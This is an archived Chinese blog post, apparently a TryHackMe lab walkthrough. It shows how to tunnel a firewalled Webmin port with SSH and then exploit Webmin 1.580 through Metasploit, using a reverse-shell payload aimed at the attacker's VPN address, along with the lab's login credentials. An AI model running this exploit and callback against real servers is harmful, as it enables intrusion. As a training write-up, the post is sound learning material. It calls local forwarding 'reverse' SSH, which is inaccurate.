---
title: 反向 SSH 暴露隐藏服务
author: Saofe1a
blog_name: Hexo
blog_url: https://saofeia.github.io/
source_url: https://saofeia.github.io/2025/04/07/%E5%8F%8D%E5%90%91%20SSH%20%E6%9A%B4%E9%9C%B2%E9%9A%90%E8%97%8F%E6%9C%8D%E5%8A%A1
published_at: '2025-04-07'
archived_at: '2027-01-01'
category: 80-dev-ops
tags:
- Hexo Theme Redefine
summary: 反向 SSH 端口转发能够 指定将远程服务器主机上的给定端口转发到本地端的给定主机和端口。例如，如果站点imgur在工作中被阻止，你可以执行 ssh -L 9000:imgur.com:80 user@example.com，然后在你的本地机器上访问
  localhost:9000，这将使用你所拥有的其他服务器加载站点i...
license: 版权归原作者所有
content_hash: sha256:b5ec5000cb8772c33b1bfe2dce53ace80199200aadae6b83e1a4805140940c71
---

> **原文标题**：反向 SSH 暴露隐藏服务
> **作者 / 博客**：Saofe1a（[Hexo](https://saofeia.github.io/)）
> **原文链接**：<https://saofeia.github.io/2025/04/07/%E5%8F%8D%E5%90%91%20SSH%20%E6%9A%B4%E9%9C%B2%E9%9A%90%E8%97%8F%E6%9C%8D%E5%8A%A1>
> **发布日期**：2025-04-07 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

反向 SSH 端口转发能够 指定将远程服务器主机上的给定端口转发到本地端的给定主机和端口。
例如，如果站点imgur在工作中被阻止，你可以执行 `ssh -L 9000:imgur.com:80 user@example.com`，然后在你的本地机器上访问 localhost:9000，这将使用你所拥有的其他服务器加载站点imgur的流量

我们默认已经使用ssh连接到目标机器，所以可以通过ssh界面在目标机上运行`ss -tulpn`命令

![](./images/01.webp)

我们可以看到在目标机的端口 10000 上所运行的服务被外部的防火墙规则阻止，但是我们可以利用反向SSH 隧道，从而实现在本地机上向我们公开目标机的端口 10000
在本地机上运行

```iseeu
ssh -L [本地IP:]本地端口:目标主机:目标端口 <username>@<ip>
这里使用
ssh -L 10000:localhost:10000 agent47@10.10.84.199
```

执行后，在本地浏览器输入`localhost:10000`，就可以访问新公开的服务（来自于远程目标机端口10000所对应的服务）

![](./images/02.webp)

反向ssh时利用msf会更麻烦一点

```iseeu
msfconsole
search Webmin 1.580
set PAYLOAD payload/cmd/unix/reverse # 设置payload，可以通过show payloads查看
options
set USERNAME agent47
set PASSWORD videogamer124
set RHOSTS localhost
set LHOST 10.13.16.58 #攻击机所使用的连接至TryHackMe平台的内部vpn ip地址
set SSL false
exploit
```

![](./images/03.webp)

![](./images/04.webp)

![](./images/05.webp)

打开已创建的会话

![](./images/06.webp)

输入命令，查看目标flag内容

![](./images/07.webp)
